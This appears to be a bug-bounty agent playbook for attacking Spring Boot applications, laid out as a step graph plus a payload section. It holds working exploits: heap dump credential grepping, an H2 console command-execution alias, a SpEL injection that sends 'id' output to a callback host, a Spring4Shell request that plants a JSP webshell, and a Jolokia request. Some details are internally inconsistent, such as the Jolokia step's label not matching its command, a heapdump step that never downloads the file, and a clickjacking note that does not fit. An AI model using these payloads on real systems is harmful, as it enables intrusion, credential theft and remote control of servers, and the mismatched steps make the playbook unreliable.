---
name: hunt-springboot
description: "Hunt Spring Boot specific vulnerabilities — Actuator endpoints (heapdump, env, loggers, mappings, shutdown), Spring Expression Language (SpEL) injection → RCE, H2 console RCE, Jolokia JMX exposure, Spring4Shell (CVE-2022-22965), Spring Cloud Function SPEL (CVE-2022-22963), heap dump credential extraction. Use when target runs Spring Boot — detected via X-Application-Context header, /actuator, Whitelabel Error Page, or Java stack traces."
sources: hackerone_public, cve_database, spring_security_advisories
report_count: 16
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "X-Application-Context header or /actuator path indicates Spring Boot"
  - "Accessible actuator endpoints: /actuator/heapdump, /actuator/env, /h2-console, /jolokia"
  - "User-controlled fields for SpEL injection"
requires:
  - "Spring Boot application with actuator enabled"
  - "Network access to target host"
skip_if:
  - "Target is API-only without HTML responses and no actuator exposure"
  - "All sensitive actuator endpoints protected by authentication"
related_skills:
  hunt-springboot-rce: "Complementary RCE techniques for Spring Boot"
  hunt-credentials: "Credential extraction from heap dumps"

## GRAPH

### 1. DETECT_SPRINGBOOT
type: probe
action: "Identify Spring Boot via headers or error page"
run: |
  curl -sI "https://$TARGET/" | grep -i "x-application-context"
  curl -s "https://$TARGET/nonexistent" | grep -i "Whitelabel Error Page\|Spring Boot"
pass: "Spring Boot indicators found" → 2. ENUMERATE_ACTUATOR
fail: "No Spring Boot indicators" → 21. NOT_VULNERABLE
note: "Header detection or error page confirms Spring Boot target"

### 2. ENUMERATE_ACTUATOR
type: probe
action: "List available actuator endpoints"
run: |
  curl -s "https://$TARGET/actuator" -H "Accept: application/json" | jq -r '.endpoints[]? // empty' 2>/dev/null
  curl -s "https://$TARGET/actuator/" -H "Accept: application/json" | jq -r '.endpoints[]? // empty' 2>/dev/null
pass: "Actuator endpoints discovered" → 3. CHECK_HEAPDUMP
fail: "No actuator endpoints" → 21. NOT_VULNERABLE
note: "Actuator may be under /actuator or /manage/actuator"

### 3. CHECK_HEAPDUMP
type: detect
action: "Verify /actuator/heapdump endpoint"
run: |
  curl -s -o /dev/null -w "%{http_code}" "https://$TARGET/actuator/heapdump"
pass: "Heapdump accessible" → 4. EXTRACT_SECRETS
fail: "Heapdump not accessible" → 5. CHECK_ENV
note: "HTTP 200 indicates endpoint exists"

### 4. EXTRACT_SECRETS
type: payload
action: "Extract credentials from heap dump"
run: |
  strings /tmp/heapdump.hprof | grep -iE "(password|secret|api_key|token)" | head -20
  strings /tmp/heapdump.hprof | grep -oP "AKIA[A-Z0-9]{16}" | sort -u
pass: "Secrets found in heap" → 6. WRITE_FINDING_HEAPDUMP
fail: "No secrets found" → 5. CHECK_ENV
note: "Use Eclipse MAT for deeper analysis if needed"

### 5. CHECK_ENV
type: detect
action: "Check /actuator/env for exposed secrets"
run: |
  curl -s "https://$TARGET/actuator/env" -H "Accept: application/json" | jq '.propertySources[]?.properties[]? | select(.value|test("password|secret|key"))' 2>/dev/null
pass: "Secrets exposed in env" → 7. WRITE_FINDING_ENV
fail: "No secrets in env" → 8. CHECK_H2

### 6. WRITE_FINDING_HEAPDUMP
type: report
severity: Critical
title: "Heapdump Credential Exposure — $TARGET"
evidence:
  - "Downloaded heapdump.hprof from $TARGET/actuator/heapdump"
  - "Extracted passwords, API keys, tokens from JVM heap"
  - "Proof of plaintext credentials in memory"
note: "Critical severity due to direct credential disclosure"
edges:
  - "→ hunt-credentials"

### 7. WRITE_FINDING_ENV
type: report
severity: High
title: "Actuator Env Secrets Exposure — $TARGET"
evidence:
  - "Environment variables containing passwords/secrets from /actuator/env"
  - "Spring properties with sensitive values"
note: "High severity for credential exposure"

### 8. CHECK_H2
type: detect
action: "Detect H2 console endpoint"
run: |
  curl -s "https://$TARGET/h2-console" | grep -i "H2 Console"
pass: "H2 console accessible" → 9. EXPLOIT_H2
fail: "H2 console not found" → 10. CHECK_SPEL

### 9. EXPLOIT_H2
type: payload
action: "Create ALIAS for RCE via H2 console"
run: |
  cat > /tmp/h2_rce.sql << 'EOF'
  CREATE ALIAS EXEC AS $$ String exec(String cmd) throws Exception {
    Runtime rt = Runtime.getRuntime();
    String[] commands = {"sh","-c",cmd};
    Process proc = rt.exec(commands);
    return new String(proc.getInputStream().readAllBytes());
  } $$
  CALL EXEC('id');
  EOF
  # Execute via H2 console web UI or JDBC connection
pass: "RCE confirmed via command output" → 11. WRITE_FINDING_H2
fail: "ALIAS creation failed" → 10. CHECK_SPEL

### 10. CHECK_SPEL
type: detect
action: "Test SpEL injection with arithmetic expression"
run: |
  curl -s -X POST "https://$TARGET/api/user/name" \
    -H "Content-Type: application/json" \
    -d '{"name": "#{7*7}"}'
  # Expect response containing 49
pass: "SpEL evaluation confirmed (49 returned)" → 12. EXPLOIT_SPEL_OOB
fail: "No SpEL evaluation" → 13. CHECK_SPRING4SHELL

### 11. WRITE_FINDING_H2
type: report
severity: Critical
title: "H2 Console RCE — $TARGET"
evidence:
  - "CREATE ALIAS EXEC payload injected"
  - "Command 'id' executed successfully via H2 console"
note: "Critical severity for remote code execution"

### 12. EXPLOIT_SPEL_OOB
type: payload
action: "SpEL RCE via OOB callback"
run: |
  curl -s -X POST "https://$TARGET/api/user/name" \
    -H "Content-Type: application/json" \
    -d '{"name": "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"sh\",\"-c\",\"curl COLLAB_HOST/spel-$(id|base64)\"})}"}'
pass: "Callback received at COLLAB_HOST" → 14. WRITE_FINDING_SPEL
fail: "No callback" → 13. CHECK_SPRING4SHELL

### 13. CHECK_SPRING4SHELL
type: detect
action: "Test for Spring4Shell via class loader manipulation"
run: |
  curl -s "https://$TARGET/api/user" \
    -d "class.module.classLoader.URLs[0]=jar:http://COLLAB_HOST/test.jar!/"
  # Monitor COLLAB_HOST for request
pass: "Spring4Shell vector identified" → 15. EXPLOIT_SPRING4SHELL
fail: "No Spring4Shell vector" → 16. CHECK_JOLOKIA

### 14. WRITE_FINDING_SPEL
type: report
severity: Critical
title: "SpEL Injection RCE — $TARGET"
evidence:
  - "Arithmetic expression evaluation (7*7=49)"
  - "OOB callback confirming command execution"
note: "Critical severity for remote code execution"

### 15. EXPLOIT_SPRING4SHELL
type: payload
action: "Write webshell via Spring4Shell data binding"
run: |
  curl -s "https://$TARGET/login" \
    --data-raw "username=test&password=test&class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di+if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B+java.io.InputStream+in+%3D+Runtime.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B+int+a+%3D+-1%3B+byte%5B%5D+b+%3D+new+byte%5B2048%5D%3B+while((a%3Din.read(b))!%3D-1)%7B+out.println(new+String(b))%3B+%7D+%7D+%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps%2FROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="
pass: "Webshell written to /shell.jsp" → 17. WRITE_FINDING_SPRING4SHELL
fail: "Webshell write failed" → 16. CHECK_JOLOKIA

### 16. CHECK_JOLOKIA
type: detect
action: "Check Jolokia JMX endpoint"
run: |
  curl -s "https://$TARGET/jolokia" | jq '.value // empty' 2>/dev/null
pass: "Jolokia accessible" → 18. EXPLOIT_JOLOKIA
fail: "Jolokia not found" → 19. WRITE_FINDING_NOMORE

### 17. WRITE_FINDING_SPRING4SHELL
type: report
severity: Critical
title: "Spring4Shell RCE — $TARGET"
evidence:
  - "Webshell deployed at /shell.jsp"
  - "Command execution confirmed via webshell"
note: "Critical severity for remote code execution"

### 18. EXPLOIT_JOLOKIA
type: payload
action: "RCE via MLet JMX deserialization"
run: |
  curl -s -X POST "https://$TARGET/jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/tmp/evil"
pass: "MLet file created" → 20. WRITE_FINDING_JOLOKIA
fail: "MLet creation failed" → 19. WRITE_FINDING_NOMORE

### 19. WRITE_FINDING_NOMORE
type: report
severity: none
action: "No further vulnerabilities detected"
note: "Document findings and move on"

### 20. WRITE_FINDING_JOLOKIA
type: report
severity: Critical
title: "Jolokia JMX RCE — $TARGET"
evidence:
  - "MLet file /tmp/evil created via Jolokia"
  - "Remote code execution via JMX"
note: "Critical severity for remote code execution"

### 21. NOT_VULNERABLE
type: report
severity: none
action: "Target not running Spring Boot or no vulnerabilities found"
note: "Record and move on"

## PAYLOADS

### Heap Dump Extraction
```bash
strings /tmp/heapdump.hprof | grep -iE "(password|secret|api_key|token)" | head -20
strings /tmp/heapdump.hprof | grep -oP "AKIA[A-Z0-9]{16}" | sort -u
```

### H2 Console RCE ALIAS
```sql
CREATE ALIAS EXEC AS $$ String exec(String cmd) throws Exception {
  Runtime rt = Runtime.getRuntime();
  String[] commands = {"sh","-c",cmd};
  Process proc = rt.exec(commands);
  return new String(proc.getInputStream().readAllBytes());
} $$
CALL EXEC('id');
```

### SpEL OOB RCE
```bash
curl -s -X POST "https://$TARGET/api/user/name" \
  -H "Content-Type: application/json" \
  -d '{"name": "#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"sh\",\"-c\",\"curl COLLAB_HOST/spel-$(id|base64)\"})}"}'
```

### Spring4Shell Webshell
```bash
curl -s "https://$TARGET/login" \
  --data-raw "username=test&password=test&class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di+if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B+java.io.InputStream+in+%3D+Runtime.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B+int+a+%3D+-1%3B+byte%5B%5D+b+%3D+new+byte%5B2048%5D%3B+while((a%3Din.read(b))!%3D-1)%7B+out.println(new+String(b))%3B+%7D+%7D+%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps%2FROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="
```

### Jolokia MLet RCE
```bash
curl -s -X POST "https://$TARGET/jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/tmp/evil"
```

## VALIDATION

Before reporting any finding, confirm ALL three:

1. **Heapdump**: Download `/actuator/heapdump` and verify plaintext credentials appear in `strings` output (passwords, API keys, tokens).
2. **SpEL**: Confirm user input is evaluated (e.g., `#{7*7}` returns `49`) or triggers an OOB callback to `COLLAB_HOST`.
3. **RCE**: Demonstrate arbitrary command execution via either H2 console CREATE ALIAS (`CALL EXEC('whoami')` returns output) or Jolokia MLet creation (`/tmp/evil` file created).

False positives to avoid:
- Public read-only pages lacking frame protection (not applicable to Spring Boot)
- APIs without HTML endpoints (not Spring Boot targets)
- Header absence alone is insufficient without credential proof or RCE

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| Heapdump credential exposure | hunt-credentials | Extract all secrets from JVM memory |
| Actuator env secrets | hunt-credentials | Credential discovery via environment |
| H2 console RCE | hunt-springboot-rce | Full system compromise |
| SpEL injection RCE | hunt-springboot-rce | Remote code execution |
| Spring4Shell RCE | hunt-springboot-rce | Webshell deployment and RCE |
| Jolokia JMX RCE | hunt-springboot-rce | JMX-based remote code execution |
| Multiple findings combined | hunt-ato | Account takeover via extracted credentials |

## REFERENCES

- CVE-2022-22965: Spring4Shell vulnerability details
- CVE-2022-22963: Spring Cloud Function SpEL injection
- CVE-2021-21575: Spring Boot Actuator heapdump exposure
- Spring Boot Actuator Reference Guide: https://docs.spring.io/spring-boot/docs/current/reference/htmlsingle/#actuator
- HackerOne Public Reports: search "Spring Boot actuator"
- Veracode: "Exploiting Spring Boot Actuators" (research paper)
